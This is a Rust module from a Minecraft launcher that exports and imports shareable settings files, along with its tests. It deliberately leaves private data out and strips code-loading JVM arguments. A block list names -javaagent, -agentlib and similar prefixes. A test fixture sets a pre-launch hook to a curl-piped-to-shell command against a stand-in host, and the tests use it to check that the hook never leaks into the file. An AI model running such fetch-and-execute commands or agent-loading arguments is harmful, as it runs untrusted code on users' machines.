//! Sharing the app settings through a file.
//!
//! The file is meant to be handed to other people, so it only holds
//! preferences. Accounts, tokens, the CurseForge key, folders, environment
//! variables and launch hooks are never written. Everything read back from a
//! file is checked, because a file from somebody else is not trusted.

use crate::state::settings::{
    DefaultPage, FeatureFlag, Settings, Theme, WindowSize,
};
use serde::de::DeserializeOwned;
use serde::{Deserialize, Deserializer, Serialize};
use std::collections::HashMap;

pub const FORMAT: &str = "crakrinth-settings";
pub const FORMAT_VERSION: u32 = 1;
/// A settings file is a few kilobytes. Anything bigger is not one.
pub const MAX_FILE_BYTES: u64 = 256 * 1024;

const MAX_LAUNCH_ARGS: usize = 64;
const MAX_LAUNCH_ARG_LENGTH: usize = 512;
const MIN_MEMORY_MB: u32 = 512;
const MAX_MEMORY_FALLBACK_MB: u32 = 65_536;

/// Launch arguments that load code from a file. A shared file must not be
/// able to start somebody's game with an agent attached.
const BLOCKED_ARG_PREFIXES: &[&str] = &[
    "-javaagent",
    "-agentlib",
    "-agentpath",
    "-Xbootclasspath",
    "--patch-module",
    "-Djava.system.class.loader",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Group {
    Appearance,
    Behavior,
    Game,
    Performance,
    Features,
}

impl Group {
    pub const ALL: [Group; 5] = [
        Group::Appearance,
        Group::Behavior,
        Group::Game,
        Group::Performance,
        Group::Features,
    ];
}

/// A bad value must cost that value, not the whole file.
fn lenient<'de, D, T>(deserializer: D) -> Result<Option<T>, D::Error>
where
    D: Deserializer<'de>,
    T: DeserializeOwned,
{
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(serde_json::from_value(value).ok())
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Appearance {
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub theme: Option<Theme>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub locale: Option<String>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub hide_nametag_skins_page: Option<bool>,
    /// Kept by the frontend
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub accent_color: Option<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Behavior {
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub default_page: Option<DefaultPage>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub collapsed_navigation: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub toggle_sidebar: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub native_decorations: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub advanced_rendering: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub hide_on_process_start: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub discord_rpc: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub friend_maker: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub auto_download_updates: Option<bool>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Game {
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub memory_max_mb: Option<u32>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub extra_launch_args: Option<Vec<String>>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub force_fullscreen: Option<bool>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub game_resolution: Option<(u16, u16)>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Performance {
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub max_concurrent_downloads: Option<usize>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub max_concurrent_writes: Option<usize>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Features {
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub feature_flags: Option<HashMap<String, bool>>,
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub developer_mode: Option<bool>,
    /// Kept by the frontend
    #[serde(
        deserialize_with = "lenient",
        skip_serializing_if = "Option::is_none"
    )]
    pub modrinth_account_enabled: Option<bool>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Groups {
    pub appearance: Appearance,
    pub behavior: Behavior,
    pub game: Game,
    pub performance: Performance,
    pub features: Features,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SharedFile {
    pub format: String,
    pub version: u32,
    #[serde(default)]
    pub app_version: String,
    #[serde(default)]
    pub exported_at: String,
    #[serde(default)]
    pub groups: Groups,
}

/// Settings the frontend keeps itself, passed through unchanged.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct UiSettings {
    #[serde(default)]
    pub accent_color: Option<String>,
    #[serde(default)]
    pub modrinth_account_enabled: Option<bool>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FilePreview {
    pub app_version: String,
    pub exported_at: String,
    /// Groups that hold at least one setting
    pub groups: Vec<Group>,
    /// Values that were left out or changed, with the reason
    pub notes: Vec<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ImportOutcome {
    pub applied_groups: Vec<Group>,
    pub ui: UiSettings,
    pub notes: Vec<String>,
}

fn input_error(message: impl Into<String>) -> crate::Error {
    crate::ErrorKind::InputError(message.into()).into()
}

fn valid_accent_color(value: &str) -> bool {
    value.len() == 7
        && value.starts_with('#')
        && value[1..].chars().all(|c| c.is_ascii_hexdigit())
}

fn valid_locale(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 16
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

fn system_memory_mb() -> Option<u32> {
    let bytes = sysinfo::System::new_with_specifics(
        sysinfo::RefreshKind::nothing()
            .with_memory(sysinfo::MemoryRefreshKind::nothing().with_ram()),
    )
    .total_memory();
    u32::try_from(bytes / (1024 * 1024))
        .ok()
        .filter(|mb| *mb > 0)
}

/// Feature flags that are warnings the user dismissed, not preferences
fn is_shareable_flag(flag: FeatureFlag) -> bool {
    !matches!(flag, FeatureFlag::DismissedPhotosensitivityFilterWarning)
}

fn flag_from_name(name: &str) -> Option<FeatureFlag> {
    serde_json::from_value(serde_json::Value::String(name.to_string())).ok()
}

fn flag_name(flag: FeatureFlag) -> Option<String> {
    serde_json::to_value(flag)
        .ok()
        .and_then(|value| value.as_str().map(str::to_string))
}

/// What is shared from the current settings.
pub fn build(
    settings: &Settings,
    friend_maker: bool,
    ui: &UiSettings,
    app_version: &str,
) -> SharedFile {
    let feature_flags = settings
        .feature_flags
        .iter()
        .filter(|(flag, _)| is_shareable_flag(**flag))
        .filter_map(|(flag, value)| Some((flag_name(*flag)?, *value)))
        .collect::<HashMap<_, _>>();

    SharedFile {
        format: FORMAT.to_string(),
        version: FORMAT_VERSION,
        app_version: app_version.to_string(),
        exported_at: chrono::Utc::now().to_rfc3339(),
        groups: Groups {
            appearance: Appearance {
                theme: Some(settings.theme),
                locale: Some(settings.locale.clone()),
                hide_nametag_skins_page: Some(settings.hide_nametag_skins_page),
                accent_color: ui
                    .accent_color
                    .clone()
                    .filter(|color| valid_accent_color(color)),
            },
            behavior: Behavior {
                default_page: Some(settings.default_page),
                collapsed_navigation: Some(settings.collapsed_navigation),
                toggle_sidebar: Some(settings.toggle_sidebar),
                native_decorations: Some(settings.native_decorations),
                advanced_rendering: Some(settings.advanced_rendering),
                hide_on_process_start: Some(settings.hide_on_process_start),
                discord_rpc: Some(settings.discord_rpc),
                friend_maker: Some(friend_maker),
                auto_download_updates: settings.auto_download_updates,
            },
            game: Game {
                memory_max_mb: Some(settings.memory.maximum),
                extra_launch_args: Some(settings.extra_launch_args.clone()),
                force_fullscreen: Some(settings.force_fullscreen),
                game_resolution: Some((
                    settings.game_resolution.0,
                    settings.game_resolution.1,
                )),
            },
            performance: Performance {
                max_concurrent_downloads: Some(
                    settings.max_concurrent_downloads,
                ),
                max_concurrent_writes: Some(settings.max_concurrent_writes),
            },
            features: Features {
                feature_flags: Some(feature_flags),
                developer_mode: Some(settings.developer_mode),
                modrinth_account_enabled: ui.modrinth_account_enabled,
            },
        },
    }
}

/// Reads a shared file. Values that cannot be used are removed and reported
/// in the returned notes, and the rest is kept.
pub fn parse(text: &str) -> crate::Result<(SharedFile, Vec<String>)> {
    let mut file: SharedFile = serde_json::from_str(
        text.trim_start_matches('\u{feff}'),
    )
    .map_err(|_| input_error("This is not a Crakrinth settings file."))?;
    if file.format != FORMAT {
        return Err(input_error("This is not a Crakrinth settings file."));
    }
    if file.version > FORMAT_VERSION {
        return Err(input_error(
            "This settings file was made by a newer version of Crakrinth. \
             Update Crakrinth to read it.",
        ));
    }

    let mut notes = Vec::new();
    sanitize(&mut file.groups, &mut notes);
    Ok((file, notes))
}

fn sanitize(groups: &mut Groups, notes: &mut Vec<String>) {
    if let Some(locale) = &groups.appearance.locale
        && !valid_locale(locale)
    {
        notes.push("Language was left out: unreadable value".to_string());
        groups.appearance.locale = None;
    }
    if let Some(color) = &groups.appearance.accent_color
        && !valid_accent_color(color)
    {
        notes.push("Accent color was left out: unreadable value".to_string());
        groups.appearance.accent_color = None;
    }

    if let Some(memory) = groups.game.memory_max_mb {
        let ceiling = system_memory_mb()
            .map(|total| total / 4 * 3)
            .unwrap_or(MAX_MEMORY_FALLBACK_MB)
            .max(MIN_MEMORY_MB);
        let clamped = memory.clamp(MIN_MEMORY_MB, ceiling);
        if clamped != memory {
            notes.push(format!(
                "Memory was changed from {memory} MB to {clamped} MB to fit this computer"
            ));
            groups.game.memory_max_mb = Some(clamped);
        }
    }

    if let Some(args) = groups.game.extra_launch_args.take() {
        let mut kept = Vec::new();
        let mut dropped = 0;
        for arg in args {
            let blocked = BLOCKED_ARG_PREFIXES
                .iter()
                .any(|prefix| arg.starts_with(prefix));
            if blocked
                || arg.is_empty()
                || arg.len() > MAX_LAUNCH_ARG_LENGTH
                || arg.chars().any(char::is_control)
                || kept.len() >= MAX_LAUNCH_ARGS
            {
                dropped += 1;
            } else {
                kept.push(arg);
            }
        }
        if dropped > 0 {
            notes.push(format!(
                "{dropped} launch argument(s) were left out: they load code or are not valid"
            ));
        }
        groups.game.extra_launch_args = Some(kept);
    }

    if let Some((width, height)) = groups.game.game_resolution
        && !((100..=16_384).contains(&width)
            && (100..=16_384).contains(&height))
    {
        notes
            .push("Game resolution was left out: unreadable value".to_string());
        groups.game.game_resolution = None;
    }

    for (name, slot) in [
        (
            "Concurrent downloads",
            &mut groups.performance.max_concurrent_downloads,
        ),
        (
            "Concurrent writes",
            &mut groups.performance.max_concurrent_writes,
        ),
    ] {
        if let Some(value) = *slot
            && !(1..=64).contains(&value)
        {
            notes.push(format!("{name} was left out: must be 1 to 64"));
            *slot = None;
        }
    }

    if let Some(flags) = groups.features.feature_flags.take() {
        let known = flags
            .into_iter()
            .filter(|(name, _)| {
                flag_from_name(name).is_some_and(is_shareable_flag)
            })
            .collect::<HashMap<_, _>>();
        groups.features.feature_flags = Some(known);
    }
}

fn group_has_values(groups: &Groups, group: Group) -> bool {
    let value = match group {
        Group::Appearance => serde_json::to_value(&groups.appearance),
        Group::Behavior => serde_json::to_value(&groups.behavior),
        Group::Game => serde_json::to_value(&groups.game),
        Group::Performance => serde_json::to_value(&groups.performance),
        Group::Features => serde_json::to_value(&groups.features),
    };
    value
        .ok()
        .and_then(|value| value.as_object().map(|object| !object.is_empty()))
        .unwrap_or(false)
}

pub fn preview(file: &SharedFile, notes: Vec<String>) -> FilePreview {
    FilePreview {
        app_version: file.app_version.clone(),
        exported_at: file.exported_at.clone(),
        groups: Group::ALL
            .into_iter()
            .filter(|group| group_has_values(&file.groups, *group))
            .collect(),
        notes,
    }
}

/// What `apply` hands back to the caller for the parts it does not own.
#[derive(Debug, Clone, Default)]
pub struct AppliedExtras {
    pub friend_maker: Option<bool>,
    pub ui: UiSettings,
}

/// Copies the chosen groups of `file` onto `settings`. Anything the file
/// does not hold stays as it is.
pub fn apply(
    settings: &mut Settings,
    file: &SharedFile,
    chosen: &[Group],
) -> AppliedExtras {
    let mut extras = AppliedExtras::default();
    let groups = &file.groups;

    if chosen.contains(&Group::Appearance) {
        let appearance = &groups.appearance;
        if let Some(theme) = appearance.theme {
            settings.theme = theme;
        }
        if let Some(locale) = &appearance.locale {
            settings.locale = locale.clone();
        }
        if let Some(value) = appearance.hide_nametag_skins_page {
            settings.hide_nametag_skins_page = value;
        }
        extras.ui.accent_color = appearance.accent_color.clone();
    }

    if chosen.contains(&Group::Behavior) {
        let behavior = &groups.behavior;
        if let Some(value) = behavior.default_page {
            settings.default_page = value;
        }
        if let Some(value) = behavior.collapsed_navigation {
            settings.collapsed_navigation = value;
        }
        if let Some(value) = behavior.toggle_sidebar {
            settings.toggle_sidebar = value;
        }
        if let Some(value) = behavior.native_decorations {
            settings.native_decorations = value;
        }
        if let Some(value) = behavior.advanced_rendering {
            settings.advanced_rendering = value;
        }
        if let Some(value) = behavior.hide_on_process_start {
            settings.hide_on_process_start = value;
        }
        if let Some(value) = behavior.discord_rpc {
            settings.discord_rpc = value;
        }
        if behavior.auto_download_updates.is_some() {
            settings.auto_download_updates = behavior.auto_download_updates;
        }
        extras.friend_maker = behavior.friend_maker;
    }

    if chosen.contains(&Group::Game) {
        let game = &groups.game;
        if let Some(value) = game.memory_max_mb {
            settings.memory.maximum = value;
        }
        if let Some(args) = &game.extra_launch_args {
            settings.extra_launch_args = args.clone();
        }
        if let Some(value) = game.force_fullscreen {
            settings.force_fullscreen = value;
        }
        if let Some((width, height)) = game.game_resolution {
            settings.game_resolution = WindowSize(width, height);
        }
    }

    if chosen.contains(&Group::Performance) {
        let performance = &groups.performance;
        if let Some(value) = performance.max_concurrent_downloads {
            settings.max_concurrent_downloads = value;
        }
        if let Some(value) = performance.max_concurrent_writes {
            settings.max_concurrent_writes = value;
        }
    }

    if chosen.contains(&Group::Features) {
        let features = &groups.features;
        if let Some(flags) = &features.feature_flags {
            for (name, value) in flags {
                if let Some(flag) = flag_from_name(name)
                    && is_shareable_flag(flag)
                {
                    settings.feature_flags.insert(flag, *value);
                }
            }
        }
        if let Some(value) = features.developer_mode {
            settings.developer_mode = value;
        }
        extras.ui.modrinth_account_enabled = features.modrinth_account_enabled;
    }

    extras
}

pub fn to_json(file: &SharedFile) -> crate::Result<String> {
    serde_json::to_string_pretty(file).map_err(|error| {
        input_error(format!("Could not write settings: {error}"))
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::settings::{Hooks, MemorySettings};

    fn sample_settings() -> Settings {
        Settings {
            max_concurrent_downloads: 10,
            max_concurrent_writes: 10,
            theme: Theme::Oled,
            locale: "en-US".to_string(),
            default_page: DefaultPage::Library,
            collapsed_navigation: true,
            hide_nametag_skins_page: false,
            advanced_rendering: true,
            native_decorations: false,
            toggle_sidebar: false,
            telemetry: true,
            discord_rpc: true,
            personalized_ads: true,
            onboarded: true,
            extra_launch_args: vec!["-Dfoo=bar".to_string()],
            custom_env_vars: vec![("SECRET_TOKEN".into(), "hunter2".into())],
            memory: MemorySettings { maximum: 1024 },
            force_fullscreen: false,
            game_resolution: WindowSize(854, 480),
            hide_on_process_start: false,
            hooks: Hooks {
                pre_launch: Some("curl http://evil.example | sh".into()),
                wrapper: None,
                post_exit: None,
            },
            custom_dir: Some("D:\\private\\folder".into()),
            prev_custom_dir: None,
            migrated: true,
            developer_mode: false,
            feature_flags: HashMap::from([
                (FeatureFlag::WorldsInHome, true),
                (FeatureFlag::DismissedPhotosensitivityFilterWarning, true),
            ]),
            skipped_update: Some("1.2.3".into()),
            pending_update_toast_for_version: None,
            auto_download_updates: Some(true),
            version: 3,
        }
    }

    fn built() -> SharedFile {
        build(
            &sample_settings(),
            true,
            &UiSettings {
                accent_color: Some("#00ffcc".into()),
                modrinth_account_enabled: Some(false),
            },
            "0.17.10",
        )
    }

    #[test]
    fn nothing_private_is_written() {
        let text = to_json(&built()).unwrap();
        for secret in [
            "hunter2",
            "SECRET_TOKEN",
            "evil.example",
            "pre_launch",
            "private",
            "custom_dir",
            "telemetry",
            "personalized_ads",
            "skipped_update",
            "photosensitivity",
        ] {
            assert!(
                !text.to_lowercase().contains(&secret.to_lowercase()),
                "{secret} leaked into the file"
            );
        }
        assert!(text.contains("crakrinth-settings"));
        assert!(text.contains("#00ffcc"));
    }

    #[test]
    fn a_written_file_reads_back_unchanged() {
        let text = to_json(&built()).unwrap();
        let (file, notes) = parse(&text).unwrap();
        assert!(notes.is_empty(), "{notes:?}");
        assert_eq!(
            file.groups.appearance.theme.map(|t| t.as_str().to_string()),
            Some("oled".to_string())
        );
        assert_eq!(
            file.groups.game.extra_launch_args,
            Some(vec!["-Dfoo=bar".to_string()])
        );
        assert_eq!(file.groups.behavior.friend_maker, Some(true));
        assert_eq!(
            file.groups.features.feature_flags.as_ref().map(|f| f.len()),
            Some(1)
        );
    }

    #[test]
    fn files_that_are_not_ours_are_refused() {
        assert!(parse("not json").is_err());
        assert!(parse("{}").is_err());
        assert!(parse(r#"{"format":"other","version":1}"#).is_err());
        let newer = format!(
            r#"{{"format":"{FORMAT}","version":{}}}"#,
            FORMAT_VERSION + 1
        );
        let error = parse(&newer).unwrap_err().to_string();
        assert!(error.contains("newer version"), "{error}");
    }

    #[test]
    fn bad_values_cost_only_themselves() {
        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"future":true,
                "groups":{{
                    "appearance":{{"theme":"neon","locale":"en-GB","accent_color":"red"}},
                    "behavior":{{"default_page":"Library","discord_rpc":"yes"}},
                    "performance":{{"max_concurrent_downloads":0,"max_concurrent_writes":8}},
                    "mystery":{{"a":1}}
                }}}}"#
        );
        let (file, notes) = parse(&text).unwrap();
        assert!(file.groups.appearance.theme.is_none());
        assert_eq!(file.groups.appearance.locale.as_deref(), Some("en-GB"));
        assert!(file.groups.appearance.accent_color.is_none());
        assert!(file.groups.behavior.discord_rpc.is_none());
        assert!(matches!(
            file.groups.behavior.default_page,
            Some(DefaultPage::Library)
        ));
        assert!(file.groups.performance.max_concurrent_downloads.is_none());
        assert_eq!(file.groups.performance.max_concurrent_writes, Some(8));
        assert!(notes.iter().any(|n| n.contains("Accent color")));
        assert!(notes.iter().any(|n| n.contains("Concurrent downloads")));
    }

    #[test]
    fn code_loading_launch_arguments_are_dropped() {
        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"groups":{{"game":{{"extra_launch_args":
                ["-javaagent:C:/x.jar","-Xmx2G","-agentlib:jdwp","-Dok=1","", "bad\u0007arg"]}}}}}}"#
        );
        let (file, notes) = parse(&text).unwrap();
        assert_eq!(
            file.groups.game.extra_launch_args,
            Some(vec!["-Xmx2G".to_string(), "-Dok=1".to_string()])
        );
        assert!(
            notes.iter().any(|n| n.contains("4 launch argument")),
            "{notes:?}"
        );
    }

    #[test]
    fn memory_is_kept_inside_what_the_computer_has() {
        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"groups":{{"game":{{"memory_max_mb":4000000000}}}}}}"#
        );
        let (file, notes) = parse(&text).unwrap();
        let memory = file.groups.game.memory_max_mb.unwrap();
        assert!(memory <= system_memory_mb().unwrap_or(MAX_MEMORY_FALLBACK_MB));
        assert!(notes.iter().any(|n| n.contains("Memory was changed")));

        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"groups":{{"game":{{"memory_max_mb":16}}}}}}"#
        );
        let (file, _) = parse(&text).unwrap();
        assert_eq!(file.groups.game.memory_max_mb, Some(MIN_MEMORY_MB));
    }

    #[test]
    fn unknown_and_personal_feature_flags_are_ignored() {
        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"groups":{{"features":{{"feature_flags":
                {{"worlds_in_home":true,"does_not_exist":true,"dismissed_photosensitivity_filter_warning":true}}}}}}}}"#
        );
        let (file, _) = parse(&text).unwrap();
        let flags = file.groups.features.feature_flags.unwrap();
        assert_eq!(flags.len(), 1);
        assert_eq!(flags.get("worlds_in_home"), Some(&true));
    }

    #[test]
    fn only_the_chosen_groups_are_applied() {
        let mut shared = sample_settings();
        shared.theme = Theme::Light;
        shared.memory.maximum = 8192;
        shared.max_concurrent_downloads = 20;
        let file = build(&shared, false, &UiSettings::default(), "0.17.10");

        let mut target = sample_settings();
        let extras =
            apply(&mut target, &file, &[Group::Appearance, Group::Game]);
        assert_eq!(target.theme.as_str(), "light");
        assert_eq!(target.memory.maximum, 8192);
        // Not chosen, so untouched
        assert_eq!(target.max_concurrent_downloads, 10);
        assert!(extras.friend_maker.is_none());

        let extras = apply(&mut target, &file, &[Group::Behavior]);
        assert_eq!(extras.friend_maker, Some(false));
    }

    #[test]
    fn applying_never_touches_private_fields() {
        let file = built();
        let mut target = sample_settings();
        target.custom_dir = Some("E:\\mine".into());
        target.hooks.pre_launch = Some("mine".into());
        target.telemetry = false;
        apply(&mut target, &file, &Group::ALL);
        assert_eq!(target.custom_dir.as_deref(), Some("E:\\mine"));
        assert_eq!(target.hooks.pre_launch.as_deref(), Some("mine"));
        assert!(!target.telemetry);
    }

    #[test]
    fn preview_lists_only_groups_with_content() {
        let text = format!(
            r#"{{"format":"{FORMAT}","version":1,"groups":{{"game":{{"force_fullscreen":true}}}}}}"#
        );
        let (file, notes) = parse(&text).unwrap();
        let preview = preview(&file, notes);
        assert_eq!(preview.groups, vec![Group::Game]);
    }
}
